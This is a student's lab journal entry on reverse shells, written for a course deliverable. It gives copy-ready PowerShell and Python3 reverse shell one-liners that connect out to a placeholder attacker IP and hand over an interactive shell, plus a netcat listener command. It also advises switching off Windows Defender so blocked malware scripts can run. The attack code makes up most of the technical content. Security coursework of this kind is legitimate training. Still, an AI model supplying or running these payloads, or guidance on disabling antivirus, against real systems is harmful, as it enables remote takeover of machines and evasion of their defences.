Deliverable 5.  Create a technical journal entry about reverse shells.  Make sure to document all the techniques you used in this lab as well as any reflections on areas you were unclear about or wish to pursue further.  Provide a link to this entry and one to your reflections if covered on another page.  Make sure to document how to turn off or hamstring Windows Defender.  This is best done in powershell.

# Reverse Shells on Windows
In order to get reverse shells working on Windows, you have to go into the Windows Defender settings and disable Windows Defender anti-virus entirely. From there, you can run scripts that would otherwise be blocked by Windows Defender for containing malware. With that said, here is the Powershell example script for a reverse shell:

```powershell
$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

Just replace the above ATTACKERIP with the IP of the device to use the reverse shell and the ATTACKERPORT for the port for the reverse shell.

# Python3 Reverse Shells
Python3 is pretty standard on most Linux distros, so having this in your back pocket can come in handy. Here is an example of a Python reverse shell:

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKING-IP",80));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

```

Once again, replace the ATTACKING-IP and the port next to it to what you actually want to use for your IP and port. Also keep in mind, the distro might just call it python and not python3, depending on if they have other aliases installed.

# Netcat Listening for Reverse Shells

Now that we have gone over the server side of reverse shells, not its time to discuss the client side. In order to set up a listener for a reverse shell, use the following command (this is an example with my own port choice):

```bash
nc -nlvp 4444
```

This uses netcat to listen for incoming reverse shells on the port 4444, but you can use whatever port you like.

# Reflection

All in all, this was a nice and easy lab. I liked looking up different languages for potential reverse shelling, as most of the time, they may have at least one compiler (or in Python's case, interpreter) installed for at least one language. So it helps to know how to reverse shell in many different languages in order to have the best chance of getting one running on any given system.